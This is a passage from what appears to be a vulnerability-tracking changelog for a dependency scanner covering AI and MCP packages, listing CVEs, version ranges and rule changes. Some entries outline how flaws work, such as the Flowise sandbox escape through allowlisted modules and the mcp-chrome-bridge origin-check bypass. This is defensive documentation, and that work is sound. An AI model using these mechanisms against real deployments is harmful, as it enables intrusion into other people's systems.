1.6.17 before 1.7.7 and `@better-auth/kysely-adapter` from 1.6.17 before 1.7.0, "a race
condition in database-backed rate limiting on PostgreSQL where the limit check is not atomic
with the counter update" (CVE-2026-110861). The `better-auth` pin,
`AAK-MCP-BETTERAUTH-CVE-2026-53512-001` (HIGH, below 1.6.13), reports the OAuth provider that
the `mcp` and `oidcProvider` plugins and `@better-auth/oauth-provider` run for an MCP server.
These four are in Magic Link, the device-authorization plugin, the OAuth Proxy plugin and the
rate limiter, and a floor raise would report 1.6.13 onwards under the provider's flaws.
Checked in the npm tarballs: the fix of the first and third, better-auth#11494 (ac54bfd6,
which derives a key per purpose under `better-auth:oauth-encryption:v1` and prefixes the
verification identifiers), is in 1.7.7 and absent from 1.7.6 and from 1.6.34, the newest
release on the `release-1.6` tag, so the 1.6 line is affected through its newest release.
CVE-2026-110862 is VulnCheck's record of GHSA-965c-763c-88jm, and CVE-2026-114607 is GitHub's
record of the same advisory, published on 22 Oct; neither is rejected, OSV lists both as
aliases, and the finding names both. CVE-2026-110861 is LOW at CVSS 3.7, and the feed's lowest
level is MEDIUM, so it is reported MEDIUM. Measured: 1.6.34 fires all four, 1.6.16 the first
three, 1.4.0-beta.17 CVE-2026-109346 alone, 1.7.0-rc.3 and 1.7.6 all but that one, and
1.3.8-beta.2 and 1.7.7 none; `@better-auth/drizzle-adapter` 1.7.6 and
`@better-auth/kysely-adapter` 1.6.31 fire CVE-2026-110861, and 1.7.7 and 1.7.0 do not. The
device-authorization and rate-limit ranges are the advisories'; they were not read in the
source.

### GHSA-g5ff-637f-6q2m and GHSA-hhww-mrg2-969h (#1129, #1143): advisory feed 2026-11-11

**LiteLLM gets no pin; `AAK-KNOWN-VULN-001` reports both after `aak update`.** Neither has a
CVE id or an NVD record. GHSA-g5ff-637f-6q2m: "An authenticated LiteLLM proxy user could read
arbitrary local files from the proxy runtime by sending a crafted `vertex_ai_credentials` value
to `/utils/transform_request`", every release below 1.95.0. GHSA-hhww-mrg2-969h: the
`/sso/debug/callback` endpoint "reflected identity-provider-controlled fields into an inline"
script block, 1.65.5 up to 1.85.0. The `litellm` pins report the MCP Streamable-HTTP auth
bypass and the skills-archive traversal below 1.84.0 (`AAK-MCP-LITELLM-CVE-2026-59822-001`),
the session-token forgery of CVE-2026-114612, and the stdio command injection below 1.83.7.
Neither record names an MCP path, and both fixes sit above the 1.84.0 floor, so a raise would
report 1.84.x under the MCP flaws. CVE-2026-114612, a proxy flaw too, got its own pin on 23 Oct,
before the advisory feed existed; since 0.6.29 a flaw off a package's MCP surface is the
feed's, as n8n's CVE-2026-119408 was on 7 Nov. Measured: 1.65.4 fires GHSA-g5ff alone, 1.65.5
and 1.84.0 fire both, 1.85.0 and 1.94.0 GHSA-g5ff alone, and 1.95.0 neither. The ranges are the
advisories'; they were not read in the source.

### CVE-2026-62197 (#1128): on the OpenClaw rule 2026-11-11

**OpenClaw's CDP discovery record joins `AAK-MCP-OPENCLAW-CVE-2026-62195-001`, with no floor
change.** NVD: "OpenClaw before 2026.6.6 contains a policy bypass vulnerability in browser CDP
discovery that accepts blocked WebSocket URLs. Attackers with lower-trust access can reach
network destinations that should have been blocked by OpenClaw policy when the affected
feature is enabled." GHSA-3x84-qq85-fj65 names npm `openclaw` below 2026.6.6. NVD published
the record on 13 Jul; the watcher filed it on 28 Oct, after the advisory reached GitHub's
global database on 21 Oct. Checked in the npm tarballs: the fix, openclaw#91747 (ade5ac03,
"validate discovered CDP websocket URLs"), checks the WebSocket URL a browser's discovery
endpoint returns against the network policy before the tool connects to it, when it ends a
running script and when it lists tabs; it is in 2026.6.6 and not in 2026.6.5. The browser tool
is the agent's, and the flaw has the rule's shape: a lower-trust caller crosses OpenClaw's own
policy. VulnCheck scores it 8.5 in CVSS 3.1 (6.3 in CVSS 4.0), HIGH like the rule, and 2026.6.6
sits below the rule's 2026.7.1 floor, so every release it affects already fires and only the
rule's `cve_references`, title, description and fix label change. Measured: 2026.6.5 fires,
2026.6.6 still fires for the rule's other records, and 2026.7.1 does not. After `aak update`
the feed's finding for GHSA-3x84 is dropped on the line where the rule reports CVE-2026-62197.

### CVE-2026-61438 (#1144): on the PraisonAI rule, and deferred for the releases after its floor

**PraisonAI's job-workflow record joins `AAK-MCP-PRAISONAI-CVE-2026-61427-001` for the range
its advisory gives; no published release fixes it.** NVD: "PraisonAI before 4.6.78 contains a
remote code execution vulnerability in JobWorkflowExecutor._exec_inline_python() due to
insufficient AST validation of workflow script steps." The executor runs the inline `script:`
steps of a YAML workflow when `PRAISONAI_ALLOW_JOB_WORKFLOWS=true`, and its import allowlist
holds `os`. GHSA-26mh-57q7-jfvr names PyPI `praisonai` below 4.6.78, the rule's floor, at CVSS
7.3, HIGH like the rule, so every release it scopes already fires. CVE-2026-62248, GitHub's
record of the same advisory, is rejected as its duplicate. The fix the advisory names is in no
published release. Checked on PyPI and at the tags: PyPI has no 4.6.78, since 4.6.81 follows
4.6.77; the v4.6.78 tag's `job_workflow.py` still lists `os`; `_exec_inline_python` is the
same in the 4.6.77, 4.6.81 and 4.6.102 wheels; and from 4.6.103 the CLI features live in
`praisonai-code`, which `praisonai` requires (4.7.24 asks for `>=0.1.21`) and loads as
`praisonai.cli.features`, and whose 0.0.1 and 0.1.21, the newest, carry the same function. So
releases from 4.6.81 are not reported for this CVE, by the rule or by the feed, which reads the
same range; the rule's limitations and remediation say so, and a fixture holds 4.6.81 as
unreported. #1144 stays open with a dated deferral for a ruling on reporting those releases.
Not run: the advisory's proof, which checks the AST and does not execute the step.

### GHSA-f897-62hf-6gxq (#1141): on the MCP TypeScript SDK rule 2026-11-11

**The SDK's body-size and batch-length record joins `AAK-MCP-TSSDK-CVE-2026-111768-001`.** It
has no CVE id and no NVD record. GHSA-f897-62hf-6gxq: "In affected versions, MCP servers
reachable over HTTP put no limit on the size of a POST body or on the number of messages in a
JSON-RPC batch. Large requests could exhaust the server's memory, and one long batch could
block it from serving anyone else." It names `@modelcontextprotocol/sdk` 1.10.0 up to 1.30.1,
`@modelcontextprotocol/server` and `@modelcontextprotocol/node` 2.0.0 up to 2.1.0, and
`@modelcontextprotocol/hono` 2.0.0 up to 2.0.1. Checked in the npm tarballs: 1.9.0 has no
Streamable HTTP server transport and 1.10.0 adds it; 1.30.1 adds a 4 MiB default body limit
and a 100-message batch limit (`DEFAULT_MAX_REQUEST_BODY_SIZE`, `MAX_BATCH_SIZE`), which
1.30.0 lacks; `@modelcontextprotocol/server` 2.1.0 has both and 2.0.0 neither; and
`@modelcontextprotocol/node` 2.1.0 and `@modelcontextprotocol/hono` 2.0.1 take
`maxRequestBodySize`, which their 2.0.0 lacks. The rule reports the same class, one request
that exhausts an HTTP server's memory, at the same CVSS 3.1 7.5, on `@modelcontextprotocol/sdk`
1.3.0 up to 1.32.0 and `@modelcontextprotocol/server` 2.0.0 up to 2.3.0. The record's ranges
for those two sit inside the rule's, so it joins, as an incident reference since
`cve_references` holds CVE ids, and a second rule would report each of those declarations
twice. Its title, description, remediation and limitations name it. The two adapters
peer-depend on `@modelcontextprotocol/server` `^2.0.0`, so they can run beside a fixed one,
and the rule does not read them: `AAK-KNOWN-VULN-001` reports `@modelcontextprotocol/node`
2.0.0 and `@modelcontextprotocol/hono` 2.0.0 after `aak update`, measured on a lockfile beside
`@modelcontextprotocol/server` 2.3.1, and 2.1.0 and 2.0.1 do not fire. With no CVE id the
feed's finding does not stand down for the rule, so after `aak update` the SDK from 1.10.0 to
1.30.0 gets both findings.

| CVE | CVSS | Package | What changed | Issue |
|---|---|---|---|---|
| GHSA-2464-fhr4-w9xw | 9.5 (4.0) | `next` (npm) | **Advisory feed, after `aak update`**: `AAK-KNOWN-VULN-001` reports 10.0.0 up to 15.5.28 and 16.0.0 up to 16.4.1, CRITICAL. No pin. | #1125 |
| GHSA-673q-mjm6-r5xr | 9.5 (4.0) | `next` (npm) | **Advisory feed, after `aak update`**: 16.0.0 up to 16.4.1, CRITICAL. No pin. | #1126 |
| CVE-2026-110862 | 9.1 | `better-auth` (npm) | **Advisory feed, after `aak update`**: 1.4.0-beta.18 up to 1.7.7, CRITICAL, with its twin CVE-2026-114607. No pin. | #1127 |
| CVE-2026-62197 | 8.5 | `openclaw` (npm) | **Joins** `AAK-MCP-OPENCLAW-CVE-2026-62195-001` (HIGH), no floor change: below 2026.6.6, under the rule's 2026.7.1 floor. | #1128 |
| GHSA-g5ff-637f-6q2m | 8.1 | `litellm` (PyPI) | **Advisory feed, after `aak update`**: below 1.95.0, HIGH. No pin. | #1129 |
| CVE-2026-94482 | 8.2 (4.0) | `next` (npm) | **Advisory feed, after `aak update`**: 13.0.0 up to 15.5.28 and 16.0.0 up to 16.4.1, HIGH. No pin. | #1134 |
| CVE-2026-109346 | 8.1 | `better-auth` (npm) | **Advisory feed, after `aak update`**: 1.3.8-beta.3 up to 1.7.0-rc.3, HIGH. No pin. | #1135 |
| GHSA-f897-62hf-6gxq | 7.5 | `@modelcontextprotocol/sdk`, `@modelcontextprotocol/server` (npm) | **Joins** `AAK-MCP-TSSDK-CVE-2026-111768-001` (HIGH): sdk 1.10.0 up to 1.30.1 and server 2.0.0, inside the rule's range. `@modelcontextprotocol/node` and `@modelcontextprotocol/hono` 2.0.0: advisory feed, after `aak update`. | #1141 |
| CVE-2026-110864 | 7.4 | `better-auth` (npm) | **Advisory feed, after `aak update`**: 1.5.0-beta.12 up to 1.7.7, HIGH. No pin. | #1142 |
| GHSA-hhww-mrg2-969h | 6.8 | `litellm` (PyPI) | **Advisory feed, after `aak update`**: 1.65.5 up to 1.85.0, MEDIUM. No pin. | #1143 |
| CVE-2026-61438 | 7.3 | `praisonai` (PyPI) | **Joins** `AAK-MCP-PRAISONAI-CVE-2026-61427-001` (HIGH), no floor change: below 4.6.78, as the advisory scopes it. Releases from 4.6.81 still ship the executor and are not reported. | #1144 |
| CVE-2026-110861 | 3.7 | `better-auth`, `@better-auth/drizzle-adapter`, `@better-auth/kysely-adapter` (npm) | **Advisory feed, after `aak update`**: 1.6.17 up to 1.7.7 (the kysely adapter up to 1.7.0), MEDIUM. No pin. | #1148 |

A GHSA id stands in the CVE column where the advisory has no CVE id. CVSS is each record's CVSS
3.1 score, the CNA's or GitHub's: VulnCheck's for the four Better Auth CVEs, OpenClaw and
PraisonAI, and GitHub's for LiteLLM and the MCP SDK. GitHub scores the three Next.js advisories
in CVSS 4.0 only.

## 2026-11-11 (v0.6.35): presence-only pins for Flowise and mcp-chrome-bridge, whose vendors will ship no fix

Two issues deferred until a fixed release are read again here, on 2026-11-11, against
NVD's API records, their CNA records and every published npm tarball, read through unpkg.
Neither vendor will ship a fix, so each becomes a presence-only pin, as mcp-ffmpeg (#1112)
and Langchain-Chatchat (#1055) did. NVD text is quoted from the API records.

### CVE-2026-119978 (#1168): new presence-only pin 2026-11-11

**Flowise gets `AAK-FLOWISE-CVE-2026-119978-001` (HIGH): npm `flowise` from 1.4.6, every
release.** NVD: "Flowise through 3.1.4 contains a sandbox escape vulnerability that allows
authenticated users to execute OS commands by abusing allowlisted langchain and mammoth
modules when ALLOW_BUILTIN_DEP=true." The custom function route runs a caller's JavaScript
in vm2's NodeVM and lets it require the packages on flowise-components'
`availableDependencies` list. vm2 treats an allowed name as the whole package folder and
loads the package in the host, so langchain's `LocalFileStore` can write a file into
mammoth's folder and the code can then require it. Bisected in the tarballs: the
`/api/v1/node-custom-function` route first ships in flowise 1.4.6 (2023-12-18), a minute
after flowise-components 1.4.7 added the CustomFunction node, and flowise 1.4.5 has
neither. Every flowise-components release from 1.4.7 to 3.1.4 lists both `langchain` and
`mammoth`; through 3.0.7 the list applies with no setting, and from 3.0.8 only with
`ALLOW_BUILTIN_DEP=true`. vm2 3.9.19 (components 1.4.7), `@flowiseai/nodevm` 3.9.25
(3.0.4) and vm2 3.11.2 (3.1.4) build the same folder matcher and load external packages in
the host by default, langchain 0.0.196 (components 1.4.7) already exports
`./storage/file_system`, and no mammoth 1.x release publishes an exports map. 3.1.4
(2026-07-29) is the last release: FlowiseAI archived the repository on 2026-08-13 and ended
the project on 2026-08-31 (FlowiseAI/Flowise discussion #6727), and the finder's write-up
the record cites expects no patch. The pin reads the same npm name and the same files as
`AAK-MCP-FLOWISE-CVE-2026-91931-001`, which reads no `flowiseai/flowise` image, so neither
does this one. The CVE record names Flowise alone (`pkg:github/FlowiseAI/Flowise`), so
`flowise-components`, which the write-up also names, is a stated limitation with a fixture
and not a second pin. The flaw is in the custom function sandbox, not in an MCP node, so
the id has no MCP area and the rule no MCP id. Measured with the scanner: a lockfile
resolving flowise 1.4.6 or 3.1.4 fires at HIGH, 1.4.5 does not, and a lockfile holding only
flowise-components 3.1.4 does not.

### CVE-2026-102878 (#847): new presence-only pin 2026-11-11

**mcp-chrome-bridge gets `AAK-MCP-CHROMEBRIDGE-CVE-2026-102878-001` (HIGH): npm
`mcp-chrome-bridge`, every release.** NVD: "mcp-chrome-bridge through 1.0.31 contains an
origin validation error in the native-server HTTP API that allows attackers to bypass CORS
restrictions." Read in every tarball from 1.0.0 to 1.0.31: the native server listens on
127.0.0.1 and serves `/mcp`, `/sse` and `/messages`. Through 1.0.29 it registers
`@fastify/cors` with `origin: true`, which accepts every origin; 1.0.30 and 1.0.31
(2025-12-30) compare the Origin with `startsWith('http://127.0.0.1')` and allow
credentials, which a host such as `127.0.0.1.example.com` passes (hangwin/mcp-chrome#384).
That issue is open with no reply, the newest upstream commit is from 2026-01-06, and no
release has followed 1.0.31, so the pin covers every release. The upstream README installs
the package globally and points a client at `http://127.0.0.1:12306/mcp` or at a path
inside the global install, neither of which names the package; the rule says so and a
limitation fixture holds both. Measured with the scanner: a package.json on 1.0.31 and a
lockfile on 1.0.0 fire at HIGH, and Google's `chrome-devtools-mcp` does not.

**designer-mcp (#1094) and Kali-GPT (#1109) are closed without a pin.** Both were deferred
until a release a project could name (the 2026-10-26 and 2026-10-28 sections). No
published package or tag ever carried either flaw, and each fix now sits where any future
release starts from: designer-mcp's c8c2951 is in its only tag, v3.0.0 (2026-10-31), and
Kali-GPT fixed `kali_gpt/tools/mcp_server.py` on main in f8abc1cf (2026-11-05). Neither has
a row.

| CVE | CVSS | Package | What changed | Issue |
|---|---|---|---|---|
| CVE-2026-119978 | 8.5 | `flowise` (npm) | **New pin** `AAK-FLOWISE-CVE-2026-119978-001` (HIGH): every version from 1.4.6, presence-only. No fixed release; the project has ended. | #1168 |
| CVE-2026-102878 | 8.1 | `mcp-chrome-bridge` (npm) | **New pin** `AAK-MCP-CHROMEBRIDGE-CVE-2026-102878-001` (HIGH): every version, presence-only. No fixed release. | #847 |

CVSS is each record's CVSS 3.1 score, VulnCheck's. Their CVSS 4.0 scores are 9.0 and 8.6.

## 2026-11-07 (v0.6.34): mcp-go's and SurrealDB's NVD records, and Go and crates.io in the advisory feed

NVD published VulnCheck's records of CVE-2026-121419 on 3 Nov 2026, which the watcher filed as
#1184, and of CVE-2026-123272 and CVE-2026-123271 on 5 Nov 2026, which it has not filed because
its queue is at the cap. AAK did nothing with any of them, with or without `aak update`: the feed
read PyPI and npm only, so `nvd_feed` dropped each record at its `pkg:cargo` or `pkg:golang`
packageURL, and AAK-KNOWN-VULN-001 opened neither a Cargo.lock nor a go.mod. GHSA-pgh9-49q4-hqcx,
GHSA-xf6j-693p-wqxx and GHSA-95vg-3r9c-2v5q are repository advisories only, with no global record,
and OSV holds nothing for the three CVEs. The fix is the class: Go and crates.io are now advisory
ecosystems, read from OSV's exports and NVD's CNA records. NVD text is quoted from the API records,
read on 2026-11-07 and saved unedited under tests/fixtures/nvd_cna.

### CVE-2026-123272 (mcp-go) and CVE-2026-123271 (ChatCLI): advisory feed 2026-11-07

**`AAK-KNOWN-VULN-001` reports Go `github.com/mark3labs/mcp-go` v0.48.0 up to v1.2.1 and
`github.com/diillson/chatcli` v1.159.0 up to v1.215.2, HIGH.** NVD on mcp-go: `OAuthHandler.fetchServerMetadata`
"contains an improper validation vulnerability" that lets a malicious MCP server declare a different
MCP server as the RFC 8707 resource indicator and replay the token it gets. Each record's CNA data is
one interval with `defaultStatus: unaffected`, so each bundled entry is that interval with its `lessThan`
as the fix. They are the records as `nvd_feed` converts them; no hand pin was added. Measured with the
scanner: a go.mod requiring mcp-go v1.1.0 fires HIGH on the `require` line and names v1.2.1; v1.2.1 and
v0.47.0 do not fire, a `replace` to v1.2.1 or to a local path does not, and a go.sum with no go.mod does
not. After `aak update` every mcp-go release also reports GO-2026-6911, a separate advisory (a redirect
followed with the client's headers) that the Go vulnerability database lists from the first release with
no fix.

### CVE-2026-121419 (surrealdb): advisory feed 2026-11-07

**`AAK-KNOWN-VULN-001` reports crates.io `surrealdb` 3.1.0 up to 3.3.0, HIGH.** NVD: SurrealDB
"contains an improper authentication vulnerability" in which the MCP BoundSubject fingerprint
uses the access method name rather than the user. VulnCheck's CNA data is one interval, 3.1.0 to
`lessThan` 3.3.0 with `defaultStatus: unaffected`, so the bundled entry is that interval with
3.3.0 as the fix. It is the record as `nvd_feed` converts it; no hand pin was added. Measured with
the scanner: a Cargo.lock resolving surrealdb 3.2.1 from a registry fires HIGH and names 3.3.0;
3.3.0 and 3.0.9 do not fire, and neither does a block with no `source` line. After `aak update`
with `--nvd-days 7` on 2026-11-07 the same lockfile reports seven more, each a separate advisory:
RUSTSEC-2026-0453 (CVE-2026-121417) from OSV, and CVE-2026-121416, CVE-2026-121418 and
CVE-2026-121420 through CVE-2026-121423 from NVD's records of CNA version data.

| CVE | CVSS | Package | What changed | Issue |
|---|---|---|---|---|
| CVE-2026-123272 | 8.0 | `github.com/mark3labs/mcp-go` (Go) | **Advisory feed**: `AAK-KNOWN-VULN-001` reports v0.48.0 up to v1.2.1 from a go.mod. | not filed |
| CVE-2026-123271 | 8.0 | `github.com/diillson/chatcli` (Go) | **Advisory feed**: `AAK-KNOWN-VULN-001` reports v1.159.0 up to v1.215.2 from a go.mod. | not filed |
| CVE-2026-121419 | 8.1 | `surrealdb` (crates.io) | **Advisory feed**: `AAK-KNOWN-VULN-001` reports 3.1.0 up to 3.3.0 from the bundled NVD entry, HIGH, fixed in 3.3.0. No pin. | #1184 |

CVSS is the record's CVSS 3.1 score, VulnCheck's. Its CVSS 4.0 score is 8.6.

## 2026-11-07 (v0.6.34): four advisories no issue named

None of these was filed by the watcher; they came up in threads on other projects. Each is
read here against OSV and NVD's API record, read on 2026-11-07. Advisory text is quoted from the
record. Every pin was measured with the scanner on a firing fixture and a negative one.

**MCP TypeScript SDK (CVE-2026-111768) gets `AAK-MCP-TSSDK-CVE-2026-111768-001`.** GHSA-46jr-4wx8-v453:
"servers put no limit on how many array elements and object keys they validated in one request. One
HTTP request within the default 4 MiB size limit could exhaust the server's memory". It affects
`@modelcontextprotocol/sdk` 1.3.0 to below 1.32.0 and `@modelcontextprotocol/server` 2.0.0 to below
2.3.0. The advisory also says "Upgrading alone changes nothing": the patched versions add
`maxToolInputElements`, off by default, so the remediation says to set it, and the limitations say the
rule reads the version and not that option. It is its own rule because its range and fix differ
from the two SDK pins beside it, and 1.31.0 fires with the task-store pin.

**MCP Toolbox for Databases (CVE-2026-11624) gets `AAK-MCP-TOOLBOX-HOSTS-001`.** NVD: "Prior to the
v0.25.0 release, users had no way to validate the origin's host. In v0.25.0, a new
"--allowed-hosts" flag was introduced alongside the existing "--allowed-origins" flag". Both default to
`*`, checked in the source at v0.24.0, v0.25.0 and v1.16.0. OSV lists the Go module only. npm's
`@toolbox-sdk/server` runs the binary of its own version, and has releases from 0.21.0, so the
pin reads it below 0.25.0. The same rule reads an MCP config that starts the server on a network
listener with either flag unset or `*`, since an upgrade alone leaves both open. The CNA scores it
9.4 in CVSS 4.0; the rule is MEDIUM because a page in a browser has to reach a listener the launch
exposes, and the launch half reports configuration rather than a release.

**anyio below 4.14.2 (CVE-2026-63374, CVE-2026-64847) joins the bundled advisory feed.** Python MCP
servers get anyio through the SDK. GHSA-82r6-8w77-94w6: "TLSStream IDNA 2003 host name encoding enables
potential TLS certificate spoofing", which GitHub rates CRITICAL, in CVSS 4.0 only.
GHSA-5p39-cfhj-2xmp: "AnyIO process-pool workers can block indefinitely on undrained stderr", MODERATE.
Both records are bundled unedited, so `AAK-KNOWN-VULN-001` reports them without `aak update`: a
uv.lock on 4.12.1 fires and one on 4.14.2 does not. browser-use 0.13.14 requires `anyio==4.12.1`, so
that project's finding says to raise its own pin, and a poetry.lock showing another package pinning the
release says the upgrade needs an override. A uv.lock records requirements for workspace members
only, so a registry parent's pin is not visible there.

| CVE | CVSS | Package | What changed | Issue |
|---|---|---|---|---|
| CVE-2026-111768 | 7.5 | `@modelcontextprotocol/sdk`, `@modelcontextprotocol/server` (npm) | **New pin** `AAK-MCP-TSSDK-CVE-2026-111768-001` (HIGH): sdk 1.3.0 to 1.32.0, server 2.0.0 to 2.3.0, a stated version required. | not filed |
| CVE-2026-11624 | 9.4 (4.0) | `@toolbox-sdk/server` (npm) | **New rule** `AAK-MCP-TOOLBOX-HOSTS-001` (MEDIUM): below 0.25.0, and a launch with either flag open. | not filed |
| CVE-2026-63374 | 9.3 (4.0) | `anyio` (PyPI) | **Advisory feed**: `AAK-KNOWN-VULN-001` reports below 4.14.2 from the bundled OSV record, CRITICAL. No pin. | not filed |
| CVE-2026-64847 | 6.8 (4.0) | `anyio` (PyPI) | **Advisory feed**: `AAK-KNOWN-VULN-001` reports below 4.14.2 from the bundled OSV record, MEDIUM. No pin. | not filed |

## 2026-11-07 (v0.6.34): #1152 to #1156

Five issues the watcher filed on 31 Oct, deferred for 0.6.31 with no scope claimed. Each is
read here against NVD's API record, its CNA record and the published packages, all read on
2026-11-07. NVD text is quoted from the API record.

**IBM Langflow OSS (#1152, #1153, #1156) joins `AAK-MCP-LANGFLOW-CVE-2026-12940-001`, with no
floor change.** NVD, CVE-2026-104317: "IBM Langflow OSS 1.0.0 through 1.12.3 could allow a
remote attacker who could reach the message broker to execute arbitrary code on the system
due to the deserialization of untrusted data." CVE-2026-18894 runs through 1.12.4 and
CVE-2026-101288 through 1.12.3. IBM's solutions name 1.12.4 and 1.12.5
(ibm.com/support/pages/node/7293015 and 7293016). The floor has been 1.13.0 since 30 Oct, so
every release they list is already reported, and only the rule's `cve_references` change.
CVE-2026-104317 and CVE-2026-18894 are 9.8 in NVD's own score and 8.1 and 6.5 in IBM's;
the table gives NVD's, as the issues do.

**n8n (#1155) gets no pin: `AAK-KNOWN-VULN-001` reports it after `aak update`.** NVD: "n8n
before 2.42.6, 2.43.x before 2.43.3, and 3.x before 3.0.1 contains a remote code execution
vulnerability via deprecated Function, Function Item, and LangChain Code nodes running
outside task runner isolation." The watcher titled it `pin floor stale` against
`AAK-MCP-N8N-CVE-2026-72768-001`, because that rule's floor is 2.41.4. That rule reports
defects on n8n's MCP surface, and a floor raise would report 2.41.4 to 2.42.5 under those flaws.
This flaw is in deprecated workflow nodes and names no MCP path, so the floor stays. VulnCheck's
CNA record names `pkg:npm/n8n`, so `aak update` maps it with no map row. Measured with
the scanner on a feed holding the record as `nvd_feed` converts it (saved unedited under
tests/fixtures/nvd_cna): an npm lockfile resolving n8n 2.42.5 or 2.43.2 fires at HIGH, and 2.42.6
or 2.43.3 does not. It is not bundled: without `aak update` it is not reported, and
`tests/test_pin_floors_vs_advisories.py` holds the bundled feed to the pins. OSV's answer for
n8n 2.42.5 today holds no record of it. npm has no 3.x release of n8n yet, so that range
is the record's and untested on a real artifact.

**LM Studio (#1154) is out of scope.** NVD: "LM Studio before 0.4.22+1 contains a path
traversal vulnerability in the model downloader's resolveDownloadRequest". The downloader is in
the desktop app, which ships from lmstudio.ai and on no registry. PyPI `lmstudio` is the Python
SDK, and npm `lmstudio` is the setup tool, so no project declares the app for a pin to read.

| CVE | CVSS | Package | What changed | Issue |
|---|---|---|---|---|
| CVE-2026-104317 | 9.8 | `langflow` (PyPI) | **Joins** `AAK-MCP-LANGFLOW-CVE-2026-12940-001`, no floor change: 1.0.0 through 1.12.3, fixed in 1.12.4. | #1152 |
| CVE-2026-18894 | 9.8 | `langflow` (PyPI) | **Joins** the same rule, no floor change: 1.0.0 through 1.12.4, fixed in 1.12.5. | #1153 |
| CVE-2026-101288 | 8.8 | `langflow` (PyPI) | **Joins** the same rule, no floor change: 1.0.0 through 1.12.3, fixed in 1.12.4. | #1156 |
| CVE-2026-119408 | 8.8 | `n8n` (npm) | **Advisory feed, after `aak update`**: `AAK-KNOWN-VULN-001` reports below 2.42.6, 2.43.0 to 2.43.3 and 3.0.0 to 3.0.1. No pin. | #1155 |
| CVE-2026-119979 | 8.8 | LM Studio (desktop app) | Out of scope: the app is on no registry. | #1154 |

## 2026-11-02 (v0.6.34): prefab-ui's NVD record by collectionURL, two sandbox rules, and the MCPHub floor

#1175 merged on 2026-11-02 and shipped without a ledger section; this one was written on
2026-11-11. It was cut for 0.6.32, which was tagged and never reached PyPI, and so was
0.6.33, so 0.6.34 (2026-11-10) is the first published release that carries it. NVD text is
quoted from the API records, read on 2026-11-11.

### CVE-2026-120338 (#1170): advisory feed and two new rules 2026-11-02

**`AAK-KNOWN-VULN-001` reports PyPI `prefab-ui` 0.14.0 up to 0.21.0 from the bundled
advisory feed, CRITICAL, and two new rules read how such a sandbox is used.** NVD: "From
prefab-ui 0.14.0 through 0.20.2 the launcher starts Deno with unrestricted --allow-read,
--allow-write, and --allow-net, and the runner leaves the Deno API on the JavaScript global
object." JFrog's CNA record names the package only by `collectionURL`
(`https://pypi.org/project/prefab-ui/`) and `packageName`, with no packageURL, so
`aak update` dropped it until #1175 taught `nvd_feed` to map a package's own registry page;
the record is bundled, saved unedited under tests/fixtures/nvd_cna.
`AAK-MCP-CODEEXEC-SANDBOX-001` (CRITICAL) reports Python that registers FastMCP's
Generative UI provider, whose `generate_prefab_ui` tool hands its `code` argument to that
sandbox, in a project that resolves prefab-ui 0.14.0 up to 0.21.0 or pins it nowhere.
`AAK-MCP-CODEEXEC-SANDBOX-002` (HIGH) reports a Deno launch with all permissions or an
unscoped one whose script hands the runtime code that is not a fixed literal and never
revokes the permission. Measured with the 0.6.34 wheel from PyPI in a clean venv: a uv.lock
resolving prefab-ui 0.20.2 or 0.14.0 gets the CRITICAL advisory finding naming 0.21.0, and
0.21.0 and 0.13.0 get nothing; a server.py that registers the provider beside 0.20.2 adds
`AAK-MCP-CODEEXEC-SANDBOX-001`, and the same files on 0.21.0 get nothing.

### CVE-2026-120323: floor raised 2026-11-02

**`AAK-MCP-MCPHUB-CVE-2026-79748-001` reports npm `@samanhappy/mcphub` below 1.1.8, up
from 1.0.32.** NVD: "A security flaw has been discovered in samanhappy MCPHub up to
1.0.45/1.1.7. Impacted is an unknown function of the file src/utils/passthroughHeaders.ts."
VulDB's record lists every 1.0.x through 1.0.45 and 1.1.x through 1.1.7 as affected, names
1.1.8 as the fix and no 1.0.x fix, and carries no packageURL or repository, so a reviewed
map row names npm `@samanhappy/mcphub` and the record is bundled. The floor moved for a
MEDIUM record (CVSS 4.3), so 1.0.32 to 1.1.7 are reported at the rule's CRITICAL, as the
langflow floor raise of 2026-10-05 did. Measured with the scanner: a package.json on 1.1.7
fires and one on 1.1.8 does not. The watcher filed no issue for it.

| CVE | CVSS | Package | What changed | Issue |
|---|---|---|---|---|
| CVE-2026-120338 | 10.0 | `prefab-ui` (PyPI) | **Advisory feed**: `AAK-KNOWN-VULN-001` reports 0.14.0 up to 0.21.0 from the bundled NVD entry, CRITICAL, fixed in 0.21.0. **New rules** `AAK-MCP-CODEEXEC-SANDBOX-001` (CRITICAL) and `AAK-MCP-CODEEXEC-SANDBOX-002` (HIGH). | #1170 |
| CVE-2026-120323 | 4.3 | `@samanhappy/mcphub` (npm) | **Floor raised** on `AAK-MCP-MCPHUB-CVE-2026-79748-001`: 1.0.32 to 1.1.8, reported at the rule's CRITICAL. | not filed |

CVSS is each record's CVSS 3.1 score: JFrog's for prefab-ui, VulDB's for MCPHub.

Dispositioned at 2026-11-02T09:48:28Z.

## 2026-10-31 (v0.6.30): lmdeploy's NVD record in the bundled advisory feed

NVD published VulnCheck's record of CVE-2026-119706 on 30 Oct 2026. Its CNA data names the
package by packageURL (`pkg:pypi/lmdeploy`), so `aak update` maps it with no map row, but the
bundled feed held only the records of 29 Oct, and OSV holds the CVE only as a git commit
range on github.com/internlm/lmdeploy, with no record for PyPI `lmdeploy`. A project that
locked lmdeploy 0.18.0 and never ran `aak update` passed every rule. No tracker issue was
filed for it. NVD text is quoted from the API record, read on 2026-10-31 and saved unedited
under tests/fixtures/nvd_cna.

### CVE-2026-119706 (lmdeploy): advisory feed 2026-10-31

**`AAK-KNOWN-VULN-001` reports `lmdeploy` 0.9.0 through 0.18.0, CRITICAL.** NVD: LMDeploy
"contains an unauthenticated remote code execution vulnerability" reached through pickled
data sent to the `/update_weights` endpoint. VulnCheck's CNA data is one interval, 0.9.0 to
`lessThanOrEqual` 0.18.0 with `defaultStatus: unaffected`, and names no fixed release, so the
bundled entry is that interval with no fix. It is the record as `nvd_feed` converts it; no
hand pin was added. Measured with the scanner: a `uv.lock` resolving lmdeploy 0.18.0 fires
CRITICAL and says the advisory lists no fixed release and 0.18.0 as the last affected one;
0.8.0 does not fire.

| CVE | CVSS | Package | What changed | Issue |
|---|---|---|---|---|
| CVE-2026-119706 | 9.8 | `lmdeploy` (PyPI) | **Advisory feed**: `AAK-KNOWN-VULN-001` reports 0.9.0 through 0.18.0 from the bundled NVD entry, CRITICAL. No fixed release; no pin. | not filed |

CVSS is the record's CVSS 3.1 score, VulnCheck's.

## 2026-10-31 (v0.6.30): MoLing and TAKO matched to what a project launches

NVD published two critical records on 30 Oct 2026 for an MCP server and an agent app that
are on neither PyPI nor npm, and neither reached a finding. Each CNA record names a vendor
